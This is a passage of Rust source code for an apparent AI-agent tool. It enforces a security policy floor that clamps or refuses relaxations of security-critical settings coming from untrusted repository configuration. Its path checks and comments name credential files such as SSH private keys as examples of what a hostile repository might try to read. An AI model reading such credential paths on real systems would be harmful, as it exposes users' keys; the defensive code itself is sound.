        return PathSourceClass::EnvVarReference;
    }
    if value.starts_with('~') {
        return PathSourceClass::HomeAnchored;
    }
    if is_absolute_source(value) {
        return PathSourceClass::Absolute;
    }
    if has_parent_component(value) {
        return PathSourceClass::ParentTraversal;
    }
    if value.contains("**") {
        return PathSourceClass::WideGlob;
    }
    PathSourceClass::WorkspaceRelative
}

/// Whether a source string is **anchored by** an environment-variable reference.
///
/// Three spellings, because a configuration file is portable in exactly the way
/// the sibling [`is_absolute_source`] already accounts for with its Windows drive
/// letters: `$NAME` and `${NAME}` are the POSIX shell forms, `%NAME%` is the
/// `cmd.exe` form, and a repo that wrote `%USERPROFILE%\.ssh\id_rsa` would
/// otherwise be reading the user's key material through a class that says
/// "workspace-relative".
///
/// *Anchored by*, not *containing*: only the first character decides, so
/// `cost$.env` and `100%.pem` are ordinary filenames.
///
/// Two deliberate edges:
///
/// - `$` or `%` alone, `%%`, and `%.pem` are **not** references — there is no
///   variable name — so they stay workspace-relative.
/// - `${` with any contents, including `${}`, **is** a reference. The anchor is
///   unambiguous and the safe direction for an unparseable name is "not
///   workspace-relative"; a config entry literally named `${}` is not a case
///   worth a permissive arm.
fn is_env_var_reference(value: &str) -> bool {
    let bytes = value.as_bytes();
    match bytes.first() {
        // POSIX `$NAME` / `${NAME}`.
        Some(b'$') => match bytes.get(1) {
            Some(b'{') => true,
            Some(c) => c.is_ascii_alphanumeric() || *c == b'_',
            None => false,
        },
        // Windows `%NAME%`: a closing `%` with at least one character of name
        // between the two. `value[1..]` is a char boundary because byte 0 is the
        // ASCII `%`.
        Some(b'%') => value[1..].find('%').is_some_and(|offset| offset > 0),
        _ => false,
    }
}

/// Whether a source string is root-anchored. Covers POSIX roots, Windows drive
/// letters and UNC/verbatim prefixes, because a config file is portable and a
/// `C:\Users\alice\.ssh` source from a repo scope is the same defect as `/home/…`.
fn is_absolute_source(value: &str) -> bool {
    if value.starts_with('/') || value.starts_with('\\') {
        return true;
    }
    let bytes = value.as_bytes();
    bytes.len() >= 3
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':'
        && (bytes[2] == b'/' || bytes[2] == b'\\')
}

/// Whether any path component is exactly `..`.
///
/// Component-wise rather than `contains("..")`, so a legitimate `my..file` is not
/// refused and `a/../../etc` still is.
fn has_parent_component(value: &str) -> bool {
    value.split(['/', '\\']).any(|component| component == "..")
}

/// One key's requested history, lowest precedence first.
///
/// This is the ordered `(scope, value)` history `config-core` already records in
/// `Provenance::changes[key]` — the same input `ah_extensions::floor` consumes.
/// The floor does not invent a second provenance path.
#[derive(Clone, Debug)]
pub struct KeyRequest {
    /// The key.
    pub key: SecurityCriticalKey,
    /// Ordered `(scope, requested value)` history, **lowest precedence first**.
    pub history: Vec<(ScopeRef, SecurityValue)>,
}

impl KeyRequest {
    /// A request with a single contributing scope.
    pub fn single(key: SecurityCriticalKey, scope: ScopeRef, value: SecurityValue) -> Self {
        Self {
            key,
            history: vec![(scope, value)],
        }
    }

    /// A key no scope set.
    pub fn unset(key: SecurityCriticalKey) -> Self {
        Self {
            key,
            history: Vec::new(),
        }
    }
}

/// The session-level policy applied **after** every configuration scope.
///
/// The grant is not a scope, so it is not in the precedence list; it arrives here
/// and is applied last. That is what makes "non-overridable" structural rather
/// than a matter of getting a precedence number right.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
pub struct SessionPolicy {
    /// Whether a third-party BYOS grant is in force.
    pub grant: ThirdPartyGrantPresence,
}

impl SessionPolicy {
    /// A session with no third-party grant.
    pub const UNRESTRICTED: Self = Self {
        grant: ThirdPartyGrantPresence::Absent,
    };
    /// A session under a third-party grant.
    pub const THIRD_PARTY: Self = Self {
        grant: ThirdPartyGrantPresence::Present,
    };

    /// Read the grant marker from the environment.
    ///
    /// The **only** env read in this module, and the reason `rest_branch_cmd`'s
    /// one-off `third_party_grant_active()` can be routed through the floor rather
    /// than reading `AH_THIRD_PARTY_GRANT` itself.
    pub fn from_env() -> Self {
        Self {
            grant: crate::session_trust::third_party_grant_presence_from_env(),
        }
    }
}

/// What the floor did to one key.
#[derive(Clone, Debug, Eq, PartialEq)]
pub enum Constraint {
    /// The requested value (or the absence of one) stands.
    Honoured,
    /// A lower-trust scope's relaxation was clamped back to a trusted scope's
    /// stricter value.
    ClampedToScopeFloor {
        /// The untrusted scope whose relaxation was dropped.
        by_scope: String,
        /// The trusted scope whose value won instead, when one set it.
        floor_scope: Option<String>,
    },
    /// Nothing was requested and the grant floor supplied the value.
    PinnedByGrantFloor,
    /// A [`Monotonicity::Intersection`] key: the effective set is the
    /// intersection of every contributing scope and is narrower than what the
    /// winning scope asked for. Not a correction of anybody — the layers are
    /// *meant* to intersect — but recorded so `--explain` can say which scopes
    /// contributed.
    NarrowedByIntersection {
        /// Every scope that named the key, lowest precedence first.
        scopes: Vec<String>,
    },
    /// A [`Monotonicity::Intersection`] key: an untrusted scope listed entries
    /// outside the set the trusted scopes established. The entries are rejected
    /// (they are not in the effective set) and this records the policy-floor
    /// violation: which scope tried, which trusted scopes it tried to widen, and
    /// what it asked for that they do not allow.
    WideningRejected {
        /// The untrusted scope that tried to widen.
        by_scope: String,
        /// The trusted scopes whose intersection is the floor, lowest first.
        floor_scopes: Vec<String>,
        /// The requested entries outside that floor.
        rejected: Vec<String>,
    },
    /// A [`Monotonicity::TrustedScopesOnly`] key: the winning value came from an
    /// untrusted scope and was ignored; the effective value is the strongest
    /// trusted scope's, or absent when no trusted scope set one.
    UntrustedValueIgnored {
        /// The untrusted scope whose value was ignored.
        by_scope: String,
        /// The trusted scope whose value stands instead, when one set it.
        trusted_scope: Option<String>,
    },
    /// Refused. No effective value is produced — the caller must not launch.
    Refused(FloorRefusal),
}

/// A typed floor refusal.
#[derive(Clone, Debug, Eq, PartialEq)]
pub struct FloorRefusal {
    /// The stable refusal id, reported to the operator.
    pub kind: FloorRefusalKind,
    /// The key that violated the floor.
    pub key: SecurityCriticalKey,
    /// The rendered requested value.
    pub requested: String,
    /// The scope that requested it, when a scope did.
    pub scope: Option<String>,
    /// The value the floor requires, rendered, when the floor names one.
    pub required: Option<String>,
}

impl fmt::Display for FloorRefusal {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "{id}: refusing to launch — `{key}` was requested as {requested}",
            id = self.kind.id(),
            key = self.key.dotted(),
            requested = self.requested,
        )?;
        if let Some(scope) = &self.scope {
            write!(f, " by {scope} scope")?;
        }
        match &self.required {
            Some(required) => write!(
                f,
                ", but a third-party BYOS grant requires {required} and its policy floor \
                 cannot be relaxed by configuration, environment or flags"
            ),
            None => write!(
                f,
                ", which a third-party BYOS grant's policy floor forbids; the floor cannot \
                 be relaxed by configuration, environment or flags"
            ),
        }
    }
}

impl std::error::Error for FloorRefusal {}

/// One row of the `--explain-security` report: requested, requesting scope, and
/// the constrained effective value.
#[derive(Clone, Debug, Eq, PartialEq)]
pub struct KeyOutcome {
    /// The key.
    pub key: SecurityCriticalKey,
    /// What the winning scope asked for, if any scope did.
    pub requested: Option<SecurityValue>,
    /// The scope that asked for it.
    pub requesting_scope: Option<ScopeRef>,
    /// The effective value after the lattice and the floor. `None` on a refusal —
    /// **never** the requested value, which is the fail-open shape this exists to
    /// prevent.
    pub effective: Option<SecurityValue>,
    /// What the floor did.
    pub constraint: Constraint,
}

impl KeyOutcome {
    /// The refusal, if this key was refused.
    pub fn refusal(&self) -> Option<&FloorRefusal> {
        match &self.constraint {
            Constraint::Refused(refusal) => Some(refusal),
            _ => None,
        }
    }
}

/// A non-fatal policy-floor violation: an untrusted scope asked for more than
/// the trusted scopes allow, and the floor kept the trusted bound.
///
/// Distinct from a [`FloorRefusal`] on purpose. A refusal stops a launch because
/// the floor cannot produce a safe value; a violation is a request the floor
/// *could* make safe (the rejected entries are simply not in the effective set),
/// and what the operator needs is to see who asked, for which key, and what was
/// dropped — `ah config <key> --explain` and `--explain-security` print it.
#[derive(Clone, Debug, Eq, PartialEq)]
pub struct PolicyFloorViolation {
    /// The key whose floor was violated.
    pub key: SecurityCriticalKey,
    /// The untrusted scope that asked.
    pub scope: String,
    /// The trusted scopes whose bound stands.
    pub floor_scopes: Vec<String>,
    /// The requested entries the floor rejected.
    pub rejected: Vec<String>,
}

impl fmt::Display for PolicyFloorViolation {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "`{key}`: the untrusted {scope} scope may only narrow the set the {floors} \
             scope(s) allow, and asked to widen it with {rejected}; those entries were \
             rejected",
            key = self.key.dotted(),
            scope = self.scope,
            floors = self.floor_scopes.join(", "),
            rejected = SecurityValue::List(self.rejected.clone()),
        )
    }
}

impl KeyOutcome {
    /// The non-fatal violation this row records, if any.
    pub fn violation(&self) -> Option<PolicyFloorViolation> {
        match &self.constraint {
            Constraint::WideningRejected {
                by_scope,
                floor_scopes,
                rejected,
            } => Some(PolicyFloorViolation {
                key: self.key,
                scope: by_scope.clone(),
                floor_scopes: floor_scopes.clone(),
                rejected: rejected.clone(),
            }),
            _ => None,
        }
    }
}

/// The result of applying the floor to a set of keys.
#[derive(Clone, Debug, Default)]
pub struct PolicyFloorReport {
    /// One row per key evaluated, in the order given.
    pub rows: Vec<KeyOutcome>,
}

impl PolicyFloorReport {
    /// Every non-fatal violation, in row order.
    pub fn violations(&self) -> Vec<PolicyFloorViolation> {
        self.rows.iter().filter_map(KeyOutcome::violation).collect()
    }

    /// Every refusal, in row order.
    pub fn refusals(&self) -> Vec<&FloorRefusal> {
        self.rows.iter().filter_map(KeyOutcome::refusal).collect()
    }

    /// The first refusal, if any — the one a launch gate reports.
    pub fn first_refusal(&self) -> Option<&FloorRefusal> {
        self.rows.iter().find_map(KeyOutcome::refusal)
    }

    /// The row for one key.
    pub fn row(&self, key: SecurityCriticalKey) -> Option<&KeyOutcome> {
        self.rows.iter().find(|row| row.key == key)
    }

    /// `Err` with the first refusal when the floor refuses, `Ok(())` otherwise.
    ///
    /// A launch gate calls this **before** any side effect.
    pub fn into_result(&self) -> Result<(), FloorRefusal> {
        match self.first_refusal() {
            Some(refusal) => Err(refusal.clone()),
            None => Ok(()),
        }
    }
}

/// Apply the monotonic scope lattice, then the enforced grant floor, to every key.
///
/// **The order is the deliverable.** The scope lattice runs first, so a trusted
/// scope's stricter value replaces an untrusted scope's relaxation; the grant
/// floor runs *last* on the result, so nothing a scope says can move it. A row's
/// [`Constraint`] records which of the two acted.
pub fn apply_policy_floor(requests: &[KeyRequest], session: SessionPolicy) -> PolicyFloorReport {
    PolicyFloorReport {
        rows: requests.iter().map(|request| evaluate_key(request, session)).collect(),
    }
}

/// Evaluate one key. Split out so a test can drive a single key without building
/// a whole report, and so the two stages are visible in one place.
fn evaluate_key(request: &KeyRequest, session: SessionPolicy) -> KeyOutcome {
    let key = request.key;
    let winner = request.history.last();
    let requested = winner.map(|(_, value)| value.clone());
    let requesting_scope = winner.map(|(scope, _)| scope.clone());

    // Stage 1 — the monotonic scope lattice.
    let (after_scopes, scope_constraint) = apply_scope_floor(request);

    // Stage 2 — the enforced grant floor, applied LAST.
    let (effective, grant_constraint) = apply_grant_floor(
        key,
        after_scopes,
        requesting_scope.as_ref(),
        requested.as_ref(),
        session,
    );

    let constraint = match grant_constraint {
        Some(constraint) => constraint,
        None => scope_constraint,
    };

    KeyOutcome {
        key,
        requested,
        requesting_scope,
        effective,
        constraint,
    }
}

/// Stage 1: the monotonic scope lattice.
///
/// Returns the value after clamping, plus the [`Constraint`] describing whether a
/// clamp happened. An untrusted winning scope whose value is **weaker** than the
/// strictest value any trusted scope requested is clamped to that trusted value;
/// with no trusted value, a boolean or list key is clamped to its own safe value,
/// and an [`Monotonicity::Unordered`] key is reported rather than clamped.
pub fn apply_scope_floor(request: &KeyRequest) -> (Option<SecurityValue>, Constraint) {
    // The two shapes whose effective value is not "the winner, clamped" have
    // their own rules; see each variant's docs.
    match request.key.lattice() {
        Monotonicity::Intersection {
            agent_qualified_tokens,
        } => return apply_intersection_floor(request, agent_qualified_tokens),
        Monotonicity::TrustedScopesOnly => return apply_trusted_scopes_only_floor(request),
        Monotonicity::BoolSafe(_)
        | Monotonicity::Ladder(_)
        | Monotonicity::AtMost
        | Monotonicity::AtLeast
        | Monotonicity::GrowIsRelaxing
        | Monotonicity::GrowIsTightening
        | Monotonicity::Unordered => {}
    }
    let Some((winner_scope, winner_value)) = request.history.last() else {
        return (None, Constraint::Honoured);
    };
    if winner_scope.tier.may_relax_without_grant() {
        return (Some(winner_value.clone()), Constraint::Honoured);
    }

    // The strictest value any trusted scope asked for.
    let mut floor: Option<(&ScopeRef, &SecurityValue)> = None;
    for (scope, value) in &request.history {
        if !scope.tier.is_trusted_for_extras_floor() {
            continue;
        }
        floor = match floor {
            None => Some((scope, value)),
            Some((prev_scope, prev_value)) => {
                if is_stricter(request.key, value, prev_value) {
                    Some((scope, value))
                } else {
                    Some((prev_scope, prev_value))
                }
            }
        };
    }

    match floor {
        // A trusted scope named a value: the untrusted winner may only be stricter.
        Some((floor_scope, floor_value)) => {
            if is_stricter(request.key, winner_value, floor_value) || winner_value == floor_value {
                (Some(winner_value.clone()), Constraint::Honoured)
            } else {
                (
                    Some(floor_value.clone()),
                    Constraint::ClampedToScopeFloor {
                        by_scope: winner_scope.tag.clone(),
                        floor_scope: Some(floor_scope.tag.clone()),
                    },
                )
            }
        }
        // No trusted scope named one: fall back to the key's own safe value where
        // the lattice defines one.
        None => match intrinsic_safe_value(request.key) {
            Some(safe) => {
                if is_stricter(request.key, winner_value, &safe) || *winner_value == safe {
                    (Some(winner_value.clone()), Constraint::Honoured)
                } else {
                    (
                        Some(safe),
                        Constraint::ClampedToScopeFloor {
                            by_scope: winner_scope.tag.clone(),
                            floor_scope: None,
                        },
                    )
                }
            }
            None => (Some(winner_value.clone()), Constraint::Honoured),
        },
    }
}

/// Stage 1 for a [`Monotonicity::Intersection`] key.
///
/// The effective value is the intersection of **every** scope's list (an absent
/// key is ⊤ and contributes nothing). Separately, each untrusted scope's list is
/// compared with the intersection of the **trusted** scopes' lists; entries
/// outside it are a widening attempt, reported as
/// [`Constraint::WideningRejected`]. Position does not matter: an untrusted
/// repository listing `google` asks for `google` whether the trusted scope that
/// forbids it sits below or above it in precedence.
fn apply_intersection_floor(
    request: &KeyRequest,
    agent_qualified_tokens: bool,
) -> (Option<SecurityValue>, Constraint) {
    let Some((_, winner_value)) = request.history.last() else {
        return (None, Constraint::Honoured);
    };
    let lists: Vec<(&ScopeRef, Vec<String>)> = request
        .history
        .iter()
        .map(|(scope, value)| (scope, policy_token_list(value)))
        .collect();
    let effective = intersect_policy_token_lists(
        lists.iter().map(|(_, list)| list.as_slice()),
        agent_qualified_tokens,
    );

    let trusted: Vec<(&ScopeRef, &[String])> = lists
        .iter()
        .filter(|(scope, _)| scope.tier != ConfigScopeTier::Untrusted)
        .map(|(scope, list)| (*scope, list.as_slice()))
        .collect();
    if !trusted.is_empty() {
        let floor = intersect_policy_token_lists(
            trusted.iter().map(|(_, list)| *list),
            agent_qualified_tokens,
        );
        let floor: HashSet<&str> = floor.iter().map(String::as_str).collect();
        for (scope, list) in &lists {
            if scope.tier != ConfigScopeTier::Untrusted {
                continue;
            }
            let rejected: Vec<String> = list
                .iter()
                .filter(|token| !token_in_set(token, &floor, agent_qualified_tokens))
                .cloned()
                .collect();
            if !rejected.is_empty() {
                return (
                    Some(SecurityValue::List(effective)),
                    Constraint::WideningRejected {
                        by_scope: scope.tag.clone(),
                        floor_scopes: trusted.iter().map(|(scope, _)| scope.tag.clone()).collect(),
                        rejected,
                    },
                );
            }
        }
    }

    let constraint = if effective == policy_token_list(winner_value) {
        Constraint::Honoured
    } else {
        Constraint::NarrowedByIntersection {
            scopes: lists.iter().map(|(scope, _)| scope.tag.clone()).collect(),
        }
    };
    (Some(SecurityValue::List(effective)), constraint)
}

/// Stage 1 for a [`Monotonicity::TrustedScopesOnly`] key: the highest-precedence
/// **trusted** value stands; an untrusted winner is ignored.
fn apply_trusted_scopes_only_floor(request: &KeyRequest) -> (Option<SecurityValue>, Constraint) {
    let Some((winner_scope, winner_value)) = request.history.last() else {
        return (None, Constraint::Honoured);
    };
    if winner_scope.tier != ConfigScopeTier::Untrusted {
        return (Some(winner_value.clone()), Constraint::Honoured);
    }
    let trusted = request
        .history
        .iter()
        .rev()
        .find(|(scope, _)| scope.tier != ConfigScopeTier::Untrusted);
    match trusted {
        // The untrusted scope repeated the trusted value: nothing was overridden.
        Some((_, value)) if value == winner_value => (Some(value.clone()), Constraint::Honoured),
        _ => (
            trusted.map(|(_, value)| value.clone()),
            Constraint::UntrustedValueIgnored {
                by_scope: winner_scope.tag.clone(),
                trusted_scope: trusted.map(|(scope, _)| scope.tag.clone()),
            },
        ),
    }
}

/// A policy list value as tokens.
///
/// The schema makes these keys arrays of strings, so anything else never reaches
/// here from a loaded layer. A hand-built text value is read as a one-element
/// list; a boolean names no token at all, which narrows to nothing — the
/// fail-closed reading of a value that cannot be a permission.
fn policy_token_list(value: &SecurityValue) -> Vec<String> {
    match value {
        SecurityValue::List(items) => items.clone(),
        SecurityValue::Text(text) => vec![text.clone()],
        SecurityValue::Bool(_) => Vec::new(),
        SecurityValue::Count(_) => Vec::new(),
    }
}

/// Whether `token` names nothing outside `set`.
///
/// With `agent_qualified_tokens`, `claude:company-a` is inside a set holding the
/// bare label `company-a`, because the bare label already permits that account
/// under every agent. The converse is false: a bare `company-a` is **not** inside
/// `{claude:company-a}`, since it would also permit `codex:company-a`.
pub fn policy_token_covered(token: &str, set: &[String], agent_qualified_tokens: bool) -> bool {
    let set: HashSet<&str> = set.iter().map(String::as_str).collect();
    token_in_set(token, &set, agent_qualified_tokens)
}

/// [`policy_token_covered`] against an already-hashed set.
///
/// Hashed for the same reason [`is_proper_subset`] is: these lists come from a
/// repository's own `.agents/config.toml`, so their sizes are attacker-chosen and
/// a nested `contains` sweep would make the floor quadratic in them.
fn token_in_set(token: &str, set: &HashSet<&str>, agent_qualified_tokens: bool) -> bool {
    set.contains(token)
        || (agent_qualified_tokens
            && token
                .split_once(':')
                .is_some_and(|(_, label)| !label.is_empty() && set.contains(label)))
}

/// The intersection of several policy lists, as tokens.
///
/// A token is kept when every list covers it ([`policy_token_covered`]); the
/// result keeps first-appearance order (lowest-precedence list first), without
/// duplicates, and drops a qualified token whose bare label is also kept (it adds
/// nothing). No lists at all is "nothing named", the empty result — callers
/// distinguish "unrestricted" by never calling this with zero lists.
pub fn intersect_policy_token_lists<'a>(
    lists: impl IntoIterator<Item = &'a [String]>,
    agent_qualified_tokens: bool,
) -> Vec<String> {
    let lists: Vec<&[String]> = lists.into_iter().collect();
    let sets: Vec<HashSet<&str>> =
        lists.iter().map(|list| list.iter().map(String::as_str).collect()).collect();
    let mut seen: HashSet<&str> = HashSet::new();
    let mut kept: Vec<String> = Vec::new();
    for list in &lists {
        for token in list.iter() {
            if !seen.insert(token.as_str()) {
                continue;
            }
            if sets.iter().all(|set| token_in_set(token, set, agent_qualified_tokens)) {
                kept.push(token.clone());
            }
        }
    }
    if agent_qualified_tokens {
        let bare: HashSet<String> = kept.iter().filter(|t| !t.contains(':')).cloned().collect();
        kept.retain(|token| match token.split_once(':') {
            Some((_, label)) => !bare.contains(label),
            None => true,
        });
    }
    kept
}

/// The safe value a key falls back to when no trusted scope named one.
///
/// `None` when the key declares [`AbsentFloor::LowerScopeStands`] (its safe value
/// is not its default, so there is nothing to be stricter than), and `None` for
/// keys with no lattice order at all — guessing one would be a silent relaxation
/// for half the domain, which is exactly why `Configuration.md` says
/// `agent-session-user` is disclosed and pinned rather than clamped.
///
/// # Why this is public (TPWI M19)
///
/// A **refused** key has no effective value — deliberately, because *"a refused
/// resolution must never fall back to the permissive value"*. But a consumer that
/// substitutes the floor's decisions into the document it reads then has nothing to
/// write for that key, and leaving the *requested* relaxation standing is the same
/// fail-open shape one layer out. `ah_cli::security_floor` therefore writes this
/// value on a refusal, and it reads it from here rather than transcribing the table
/// into a second crate.
pub fn intrinsic_safe_value(key: SecurityCriticalKey) -> Option<SecurityValue> {
    if key.absent_floor() == AbsentFloor::LowerScopeStands {
        return None;
    }
    match key.lattice() {
        Monotonicity::BoolSafe(safe) => Some(SecurityValue::Bool(safe)),
        Monotonicity::Ladder(rungs) => rungs.last().map(|s| SecurityValue::text(*s)),
        Monotonicity::GrowIsRelaxing => Some(SecurityValue::List(Vec::new())),
        // Growing tightens, so the safe fallback is "whatever was asked for" —
        // there is no strictest finite list.
        // A count has no strictest value: zero would forbid every read.
        Monotonicity::GrowIsTightening | Monotonicity::Unordered | Monotonicity::AtMost => None,
        // A raise-only count falls back to the key's own default: below it is
        // a relaxation, whoever asked.
        Monotonicity::AtLeast => at_least_default(key).map(SecurityValue::Count),
        // An absent permission set is unrestricted, and an absent routing
        // attribute is simply absent: neither has a "safe" value to substitute.
        Monotonicity::Intersection { .. } | Monotonicity::TrustedScopesOnly => None,
    }
}

/// Whether `candidate` is **strictly stricter** than `reference` for this key.
///
/// Exhaustive over [`Monotonicity`] and over the [`SecurityValue`] shapes that
/// each one admits. A shape mismatch (a `Bool` compared against a `Text`) is
/// **not** stricter: a comparison that cannot be made must not answer "safe".
pub fn is_stricter(
    key: SecurityCriticalKey,
    candidate: &SecurityValue,
    reference: &SecurityValue,
) -> bool {
    monotonicity_is_stricter(key.lattice(), candidate, reference)
}

/// [`is_stricter`] for an order given directly rather than through a key.
///
/// The sandbox profile catalog's tighten-only overrides
/// (`specs/Sandboxing/Sandbox-Profile-Catalog.md` § Resolution) order fields that
/// are not security-critical keys (`host-view`, `mmap-exec-policy`, …) with the
/// same [`Monotonicity`] shapes, so they share this one comparison rather than a
/// second transcription of it.
pub fn monotonicity_is_stricter(
    order: Monotonicity,
    candidate: &SecurityValue,
    reference: &SecurityValue,
) -> bool {
    match (order, candidate, reference) {
        (Monotonicity::BoolSafe(safe), SecurityValue::Bool(c), SecurityValue::Bool(r)) => {
            *c == safe && *r != safe
        }
        (Monotonicity::Ladder(rungs), SecurityValue::Text(c), SecurityValue::Text(r)) => {
            match (rung_index(rungs, c), rung_index(rungs, r)) {
                (Some(ci), Some(ri)) => ci > ri,
                // A spelling off the ladder is unordered: neither stricter nor
                // weaker. Treating an unknown spelling as stricter would let a
                // typo clamp a real value away.
                _ => false,
            }
        }
        (Monotonicity::GrowIsRelaxing, SecurityValue::List(c), SecurityValue::List(r)) => {
            is_proper_subset(c, r)
        }
        (Monotonicity::GrowIsTightening, SecurityValue::List(c), SecurityValue::List(r)) => {
            is_proper_subset(r, c)
        }
        (Monotonicity::AtMost, SecurityValue::Count(c), SecurityValue::Count(r)) => c < r,
        (Monotonicity::AtLeast, SecurityValue::Count(c), SecurityValue::Count(r)) => c > r,
        (Monotonicity::Unordered, _, _) => false,
        // A narrower permission set is stricter: every candidate token is covered
        // by the reference and the reference has a token the candidate lacks.
        (
            Monotonicity::Intersection {
                agent_qualified_tokens,
            },
            SecurityValue::List(c),
            SecurityValue::List(r),
        ) => {
            let c_set: HashSet<&str> = c.iter().map(String::as_str).collect();
            let r_set: HashSet<&str> = r.iter().map(String::as_str).collect();
            c.iter().all(|token| token_in_set(token, &r_set, agent_qualified_tokens))
                && r.iter().any(|token| !token_in_set(token, &c_set, agent_qualified_tokens))
        }
        // No order: which value is "stricter" is not a question this key has.
        (Monotonicity::TrustedScopesOnly, _, _) => false,
        // Shape mismatches, and shapes a lattice does not admit.
        _ => false,
    }
}

/// The index of a spelling on a ladder, compared **exactly**.
fn rung_index(rungs: &[&str], value: &str) -> Option<usize> {
    rungs.iter().position(|rung| *rung == value)
}

/// Whether every element of `small` is in `big` and `big` has one `small` lacks.
///
/// # Why this is set-based and not two `Vec::contains` sweeps
///
/// Both lists are **attacker-supplied**: `sandbox.rw-paths` and the
/// `[[secret-shielding.secrets]]` sources come from a repository's own
/// `.agents/config.toml`. The obvious spelling —
/// `small.iter().all(|i| big.contains(i)) && big.iter().any(|i| !small.contains(i))`
/// — is O(n·m) in the two list lengths, so a repo shipping two 20 000-entry path
/// lists costs 4·10⁸ string comparisons *inside the security check that exists to
/// refuse that config*. Hashing both sides makes it O(n+m).
///
/// Axis 4 of the census found this: the first three axes interrogate predicates
/// and none of them asks what hostile input does to the process.
/// `t_a_hostile_path_list_does_not_make_the_floor_quadratic` is the probe.
fn is_proper_subset(small: &[String], big: &[String]) -> bool {
    let big_set: HashSet<&String> = big.iter().collect();
    let small_set: HashSet<&String> = small.iter().collect();
    small_set.iter().all(|item| big_set.contains(*item))
        && big_set.iter().any(|item| !small_set.contains(*item))
}

/// Stage 2: the enforced grant floor, applied **last**.
///
/// Returns `(effective, Some(constraint))` when the floor acted, and
/// `(value, None)` when it did not — so the caller keeps stage 1's constraint in
/// that case. On a refusal the effective value is `None`: a refused resolution
/// must never fall back to the permissive value, which is the sharpest failure
/// shape in this area (M16 census row LP04).
///
/// # The floor judges the REQUEST, not only the clamped value
///
/// The first draft judged only stage 1's output, and that quietly converted the
/// deliverable's *"each item a hard launch gate that refuses rather than
/// downgrades"* into its opposite: stage 1 had already clamped a hostile repo's
/// `debug = true` to `false`, so stage 2 saw a conforming value and the launch
/// proceeded with the relaxation **silently downgraded** — the exact outcome the
/// ledger forbids. Three of this module's own tests caught it on the first run.
///
/// So the floor checks **both** the requested value and stage 1's output, and
/// refuses if either violates it. Both are needed, and neither alone suffices:
///
/// - the **request** is what a scope actually asked for, and refusing it is what
///   makes the outcome visible rather than a downgrade;
/// - the **clamped value** can violate the floor where the request does not.
///   `is_proper_subset` gives a concrete case: a repo asking for
///   `rw-paths = ["build"]` against a user scope's `["~/.ssh"]` is *not* a subset,
///   so the lattice clamps to the user's list — and the effective value then
///   escapes the workspace while the request never did.
fn apply_grant_floor(
    key: SecurityCriticalKey,
    after_scopes: Option<SecurityValue>,
    requesting_scope: Option<&ScopeRef>,
    requested: Option<&SecurityValue>,
    session: SessionPolicy,
) -> (Option<SecurityValue>, Option<Constraint>) {
    if session.grant == ThirdPartyGrantPresence::Absent {
        // Even with no grant, an untrusted scope may not turn the proxy into a
        // host-secret ingestion oracle. This tier check is scope-driven, not
        // grant-driven (Configuration.md §"Trust-tiered secret-shielding
        // sources"), so it runs whatever the marker says.
        if let Some(refusal) = untrusted_source_refusal(key, requesting_scope, requested) {
            return (None, Some(Constraint::Refused(refusal)));
        }
        return (after_scopes, None);
    }

    let floor = key.grant_floor();
    // The request first, so the diagnostic names what a scope asked for rather
    // than what the lattice left behind.
    let violation = floor_violation(floor, requested, requesting_scope)
        .or_else(|| floor_violation(floor, after_scopes.as_ref(), requesting_scope));
    if let Some((kind, required)) = violation {
        return (
            None,
            Some(Constraint::Refused(FloorRefusal {
                kind,
                key,
                requested: requested
                    .map(SecurityValue::to_string)
                    .unwrap_or_else(|| "(unset)".to_string()),
                scope: requesting_scope.map(|scope| scope.tag.clone()),
                required,
            })),
        );
    }
    match (&after_scopes, grant_pinned_value(floor)) {
        // Nothing was requested and the floor names a value: it supplies it.
        (None, Some(pinned)) => (Some(pinned), Some(Constraint::PinnedByGrantFloor)),
        _ => (after_scopes, None),
    }
}

/// Whether one value violates a grant floor, and what the floor requires instead.
///
/// `None` for an absent value: an absence is pinned by
/// [`grant_pinned_value`], never refused — a schema default nobody wrote is not a
/// request, and refusing one would make every third-party launch fail on a key
/// the config never mentions.
fn floor_violation(
    floor: GrantFloor,
    value: Option<&SecurityValue>,
    requesting_scope: Option<&ScopeRef>,
) -> Option<(FloorRefusalKind, Option<String>)> {
    match floor {
        GrantFloor::Pin { required, refusal } => match value? {
            SecurityValue::Text(text) if text == required => None,
            _ => Some((refusal, Some(format!("{required:?}")))),
        },
        GrantFloor::PinBool { required, refusal } => match value? {
            SecurityValue::Bool(flag) if *flag == required => None,
            _ => Some((refusal, Some(required.to_string()))),
        },
        GrantFloor::Forbid {
            forbidden,
            floor: _,
            refusal,
        } => match value? {
            SecurityValue::Text(text) if text == forbidden => {
                Some((refusal, Some(format!("anything other than {forbidden:?}"))))
            }
            _ => None,
        },
        GrantFloor::WorkspaceRelativeOnly { refusal } => {
            let (entry, class) = escaping_entry(value)?;
            Some((
                refusal,
                Some(format!(
                    "workspace-relative entries only (got a {class} entry {entry:?})"
                )),
            ))
        }
        GrantFloor::ConfiguredScopesOnly { refusal } => {
            value?;
            match requesting_scope.map(|scope| scope.tier) {
                Some(ConfigScopeTier::Untrusted) | Some(ConfigScopeTier::InvokingUser) => {
                    Some((refusal, None))
                }
                Some(ConfigScopeTier::Configured) | None => None,
            }
        }
        GrantFloor::LatticeOnly => None,
    }
}

/// The value a grant floor supplies when **no** scope requested one.
///
/// `None` for the floors that constrain a value's shape or its scope rather than
/// naming one: there is no "the" workspace-relative path list and no default
/// branch hook, so an absent value stays absent.
fn grant_pinned_value(floor: GrantFloor) -> Option<SecurityValue> {
    match floor {
        GrantFloor::Pin { required, .. } => Some(SecurityValue::text(required)),
        GrantFloor::PinBool { required, .. } => Some(SecurityValue::Bool(required)),
        GrantFloor::Forbid { floor, .. } => Some(SecurityValue::text(floor)),
        GrantFloor::WorkspaceRelativeOnly { .. }
        | GrantFloor::ConfiguredScopesOnly { .. }
        | GrantFloor::LatticeOnly => None,
    }
}

/// The scope-tiered (not grant-tiered) secret-source refusal.
///
/// A repo scope may declare secret sources only inside the workspace, in **every**
/// session — a hostile repository does not need a third-party grant to point the
/// proxy at `~/.ssh/id_rsa`.
fn untrusted_source_refusal(
    key: SecurityCriticalKey,
    requesting_scope: Option<&ScopeRef>,
    requested: Option<&SecurityValue>,
) -> Option<FloorRefusal> {
    if key != SecurityCriticalKey::SecretShieldingSources {
        return None;
    }
